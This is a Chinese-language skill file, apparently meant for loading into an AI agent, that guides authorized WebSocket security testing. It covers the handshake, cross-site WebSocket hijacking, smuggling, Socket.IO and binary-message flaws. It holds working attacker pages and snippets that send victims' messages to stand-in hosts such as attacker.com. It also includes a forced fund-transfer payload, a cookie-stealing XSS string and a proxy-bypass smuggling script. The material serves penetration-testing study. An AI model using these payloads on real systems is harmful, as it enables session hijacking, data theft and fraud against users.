---
name: websocket-security
description: >-
  WebSocket 握手、CSWSH、工具（wsrepl、ws-harness、Burp）以及常见缺陷。当应用使用实时通道、聊天、通知或基于 WebSocket 的 API 时使用。
---

# SKILL: WebSocket 安全

> **AI 加载指令**：本技能涵盖 WebSocket 协议基础、跨站 WebSocket 劫持（CSWSH）、实用工具桥接以及常见漏洞类别。仅在**授权**测试中使用；将 token 和消息内容视为敏感数据。对于 REST/GraphQL 配套测试，当工作区中存在 **[api-sec](../api-sec/SKILL.md)** 时请交叉加载。

## 0. 快速开始

在代理或原始流量审查期间，留意以下内容：

```http
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Sec-WebSocket-Protocol: optional-subprotocol
```

服务器成功响应指标：

```http
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Accept: s3pPLMBiTxaQ9kYGzzhZRbK+xOo=
```

**路由提示**：在 Burp/browser DevTools 中，过滤 `101` 和 `Upgrade: websocket`；对于更深入的 API 测试，通过 `api-sec` 对齐认证/授权模型。

---

## 1. 协议基础

### 客户端请求（典型）

- **`Upgrade: websocket`** 与 **`Connection: Upgrade`** — 必需的升级握手。
- **`Sec-WebSocket-Key`** — base64 随机值；服务器用魔法 GUID 做哈希并响应 **`Sec-WebSocket-Accept`**。
- **`Sec-WebSocket-Version: 13`** — 当前用于浏览器互操作的标准版本。

### 服务器响应

- **`HTTP/1.1 101 Switching Protocols`** — 握手完成；后续帧为遵循 RFC 的 WebSocket 二进制/文本帧。

最小概念流程：

```text
Client: HTTP GET + Upgrade headers
Server: 101 + Sec-WebSocket-Accept
Channel: framed messages (text/binary), ping/pong, close
```

---

## 2. 跨站 WebSocket 劫持（CSWSH）

### 条件

- 服务器在 WebSocket 握手上**不校验 `Origin`**（或等效绑定），**并且**
- 受害者在目标站点上拥有**活动会话**（基于 cookie 或浏览器中存储的凭据）。

那么，受害者浏览器中加载的恶意页面就可以**以受害者身份**打开 WebSocket，其思路类似 CSRF，但针对的是**持久双向通道**。

### 概念验证模式（仅限实验室 / 授权目标）

```javascript
const ws = new WebSocket('wss://vulnerable.example.com/messages');
ws.onopen = () => { ws.send('HELLO'); };
ws.onmessage = (event) => {
  fetch('https://attacker.example.net/?' + encodeURIComponent(event.data));
};
```

**测试提示**：确认是否校验了 **`Origin`**、是否发送了 **cookies**（`SameSite` 规则），以及是否需要 **subprotocol** 或**自定义请求头**——缺少这些检查会增加 CSWSH 风险。

---

## 3. 使用工具测试

### wsrepl

```bash
pip install wsrepl
wsrepl -u wss://target.example.com/ws -P auth_plugin.py
```

使用**插件**在 WebSocket 生命周期内复现浏览器 cookie、请求头或 token 刷新。

### ws-harness（为其他工具桥接到 HTTP）

```bash
python ws-harness.py -u "ws://127.0.0.1:8765/path" -m ./message.txt
```

通过桥接后的 HTTP 接口配合 SQL 注入工具的下游用法示例（将 URL 调整为本地监听器）：

```bash
sqlmap -u "http://127.0.0.1:8000/?fuzz=test" --batch
```

### Burp Suite 生态

- **SocketSleuth** — 在 Burp 中检查和操纵 WebSocket 流量。
- **WebSocket Turbo Intruder** — 高速或脚本化的消息 fuzzing。

---

## 4. 常见漏洞

| 问题 | 为何重要 |
|-------|----------------|
| 缺少 **`Origin`** 校验 | 使攻击者控制的页面能够实施 **CSWSH** |
| **URL 中的认证 token**（`wss://host/ws?token=...`） | 日志、代理、Referer 泄露、浏览器历史记录 |
| 消息**无速率限制** | 滥用、暴力破解、DoS |
| **使用 `ws://` 而非 `wss://`** | 传输明文（MITM） |
| **消息体中的注入** | 若内容在其他位置被存储/反射，则可能导致 SQLi、命令注入或 XSS |

敏感 URL 反模式示例：

```text
wss://api.example.com/stream?access_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

优先使用符合产品约束的 **Sec-WebSocket-Protocol**、**首消息认证** 或 **cookie + CSRF token** 模式。

---

## 5. 决策树

1. **识别端点** — 从 JS 包、Swagger 或 `101` 响应中识别；注意 `wss` 与 `ws`。
2. **握手审查** — **`Origin`**、**Host** 和 **Cookie** 策略是否正确？查询字符串中是否有 token？
3. **会话绑定** — 在 Burp 中用**其他用户的** cookie jar 重连；比较订阅主题和数据泄露情况。
4. **CSWSH** — 加载一个**本地 HTML** 页面，在受害者会话处于活动状态时连接目标；验证服务器是否拒绝错误的 **Origin** 或使用非 cookie 密钥。
5. **消息语义** — 对 JSON/文本 payload 做 fuzzing 检测注入；镜像 HTTP API 测试中的相同逻辑。
6. **传输** — 标记生产环境中的 **`ws://`**；验证 TLS 与 HSTS 的对齐情况。

---

## 6. 相关路由

- 来自 **[api-sec](../api-sec/SKILL.md)** — 同一批 WebSocket 路由背后的 HTTP API 通常**镜像**了认证、授权、IDOR 和速率限制。

**注意**：WebSocket 通常与 REST 共享会话和权限模型；使用 `api-sec` 在同一后端上对齐认证和资源边界。

---

## 7. CSWSH — 逐步利用

### 步骤 1：确认 WS 握手无 Origin 校验

```text
# In Burp: intercept the WebSocket upgrade request
# Change Origin header to: https://attacker.com
# If 101 Switching Protocols returned → no Origin validation
# If 403/rejected → Origin is checked (test subdomain variants)
```

### 步骤 2：构造攻击者页面

```html
<html>
<body>
<script>
const ws = new WebSocket('wss://target.com/ws');

ws.onopen = function() {
    // Connection established as victim (cookies sent automatically)
    console.log('Connected as victim');
    // Send commands as victim
    ws.send(JSON.stringify({action: 'get_profile'}));
    ws.send(JSON.stringify({action: 'list_messages'}));
};

ws.onmessage = function(event) {
    // Exfiltrate all received messages
    fetch('https://attacker.com/collect', {
        method: 'POST',
        body: event.data
    });
};

ws.onerror = function(err) {
    fetch('https://attacker.com/error?e=' + encodeURIComponent(err));
};
</script>
</body>
</html>
```

### 步骤 3：Cookie 与会话劫持

```text
Browser behavior for WebSocket:
- Cookies for the target domain ARE sent automatically in the upgrade request
- SameSite=None cookies always sent
- SameSite=Lax cookies: NOT sent (WebSocket is not top-level navigation)
- SameSite=Strict cookies: NOT sent

Key question: is the session cookie SameSite=None or legacy (no SameSite attribute)?
→ Legacy cookies default to Lax in modern Chrome but None in older browsers
```

### 步骤 4：以受害者身份读写消息

```javascript
// Attacker can both READ and WRITE on the WebSocket
// Read: financial data, private messages, admin commands
// Write: transfer funds, change settings, send messages as victim

ws.onopen = () => {
    // Write: perform actions as victim
    ws.send(JSON.stringify({
        action: 'transfer',
        to: 'attacker_account',
        amount: 10000
    }));
};

ws.onmessage = (e) => {
    const data = JSON.parse(e.data);
    if (data.type === 'balance') {
        // Read: exfiltrate sensitive data
        navigator.sendBeacon('https://attacker.com/data',
            JSON.stringify(data));
    }
};
```

---

## 8. WebSocket 走私

### 概念

利用 WebSocket 升级绕过反向代理限制，然后通过 WebSocket 连接隧道传输任意 HTTP 流量。

### 基于升级的代理绕过

```text
1. Reverse proxy restricts access to /admin (returns 403)
2. Client sends legitimate WebSocket upgrade to /ws
3. Proxy allows the upgrade (101 response)
4. After upgrade, proxy stops inspecting the connection (raw TCP passthrough)
5. Client sends raw HTTP request through the "WebSocket" connection:
   GET /admin HTTP/1.1
   Host: backend-server
6. Backend processes the HTTP request → 200 OK with admin content
```

### H2-over-WebSocket 走私

```text
1. Connect to target via WebSocket
2. After upgrade, send HTTP/2 preface through the WebSocket tunnel
3. Backend HTTP/2 handler processes the smuggled requests
4. Bypass WAF/proxy rules that only inspect HTTP/1.1 traffic
```

### 使用 Python 实现

```python
import websocket
import ssl

ws = websocket.create_connection(
    'wss://target.com/ws',
    header=['Origin: https://target.com'],
    sslopt={"cert_reqs": ssl.CERT_NONE}
)

# After upgrade, send raw HTTP through the tunnel
smuggled_request = (
    b"GET /admin/users HTTP/1.1\r\n"
    b"Host: internal-backend\r\n"
    b"Connection: close\r\n\r\n"
)
ws.send(smuggled_request, opcode=0x2)  # binary frame
response = ws.recv()
print(response)
```

### 各代理的特定行为

| 代理 | WebSocket 隧道行为 |
|-------|--------------------------|
| Nginx | 101 之后透传原始 TCP — 若后端不校验 WS 帧则可走私 |
| HAProxy | 取决于 `option http-server-close` 与 `tunnel` 模式 |
| AWS ALB | 终止 WebSocket — 重新组帧流量，走私难度更高 |
| Cloudflare | 检查 WebSocket 帧 — 原始 HTTP 走私被阻断 |
| Varnish | 原生不支持 WebSocket — 升级可能完全绕过缓存 |

---

## 9. SOCKET.IO 特定漏洞

### 命名空间注入

Socket.IO 支持命名空间（`/admin`、`/chat`）。如果仅对默认命名空间做授权：

```javascript
// Client connects to privileged namespace without auth check
const adminSocket = io('https://target.com/admin');
adminSocket.on('connect', () => {
    adminSocket.emit('list_users');
});

// Server may not verify that the client is authorized for /admin namespace
```

### 事件名注入

如果事件名源自用户输入：

```javascript
// Server-side vulnerable pattern:
socket.on(userInput, handler);

// Attacker sends event name that matches internal event:
socket.emit('__disconnect');     // force disconnect other clients
socket.emit('connection');        // re-trigger connection handler
socket.emit('error');             // trigger error handler
```

### 确认回调滥用

Socket.IO 的 acknowledgement 可以返回数据。如果服务器在 ack 回调中发送敏感数据：

```javascript
socket.emit('get_data', {id: 'admin'}, (response) => {
    // response may contain data the client shouldn't have access to
    fetch('https://attacker.com/exfil', {
        method: 'POST',
        body: JSON.stringify(response)
    });
});
```

### 轮询回退 CSRF

当 WebSocket 不可用时，Socket.IO 会回退到 HTTP 长轮询。轮询传输使用带 cookie 的常规 HTTP 请求 → 若无额外 token 校验则易受 CSRF 攻击：

```text
POST /socket.io/?EIO=4&transport=polling&sid=SESSION_ID
Content-Type: application/octet-stream

4{"type":2,"data":["transfer",{"to":"attacker","amount":1000}]}
```

---

## 10. WebSocket 消息注入

### 在被拦截的连接中（对 `ws://` 的 MITM）

如果应用使用 `ws://`（未加密），同一网络上的攻击者可以注入消息：

```text
1. ARP spoofing or network position to intercept traffic
2. Identify WebSocket frames in TCP stream
3. Inject crafted frames between legitimate messages
4. Both client→server and server→client injection possible
```

### 应用层注入

当 WebSocket 消息未经净化就被拼接或插值时：

```javascript
// Vulnerable server-side handler:
socket.on('chat', (msg) => {
    // If msg contains JSON metacharacters:
    broadcast(`{"user":"${username}","msg":"${msg}"}`);
    // Injection: msg = '","admin":true,"msg":"hacked'
    // Result: {"user":"attacker","msg":"","admin":true,"msg":"hacked"}
});
```

### 通过 WebSocket 的存储型 XSS

```text
1. Send WebSocket message: <img src=x onerror=alert(document.cookie)>
2. Server stores message and broadcasts to all connected clients
3. If client renders message as HTML → stored XSS
4. All connected users affected simultaneously
```

---

## 11. 二进制 WebSocket 消息操纵

### Protobuf 反序列化

使用 Protocol Buffers over WebSocket 的应用可能易受以下问题影响：

```text
1. Capture binary WebSocket frame
2. Decode protobuf structure (use protoc --decode_raw or protobuf-inspector)
3. Modify field values (e.g., change user_id, amount, role)
4. Re-encode and send modified frame
5. Server deserializes without re-validating field constraints
```

```bash
# Decode captured binary frame
echo "CAPTURED_HEX" | xxd -r -p | protoc --decode_raw

# Output: field structure with types and values
# Modify, re-encode, send back through WebSocket
```

### MessagePack 反序列化

```python
import msgpack
import websocket

ws = websocket.create_connection('wss://target.com/ws')

# Decode received binary message
raw = ws.recv()
data = msgpack.unpackb(raw, raw=False)
# data = {'action': 'get_balance', 'user_id': 123}

# Modify and re-send
data['user_id'] = 1  # IDOR: access admin's balance
ws.send(msgpack.packb(data), opcode=0x2)
```

### 类型混淆攻击

二进制序列化格式可能允许类型混淆：

```text
# Original: user_id as integer (field type 0)
# Modified: user_id as string "1 OR 1=1" (field type 2)
# If server doesn't validate types after deserialization → SQL injection

# Original: is_admin as boolean false (0x00)
# Modified: is_admin as boolean true (0x01)
# Direct privilege escalation if server trusts deserialized values
```

### 二进制 WebSocket 分析工具

| 工具 | 用途 |
|------|---------|
| Burp Suite + SocketSleuth | 拦截并修改二进制帧 |
| `protobuf-inspector` | 解码未知 protobuf 结构 |
| `msgpack-tools` | MessagePack 编解码 CLI |
| `wsdump` (websocket-client) | 原始帧捕获与重放 |
| Wireshark | 在协议层解析 WebSocket 帧 |
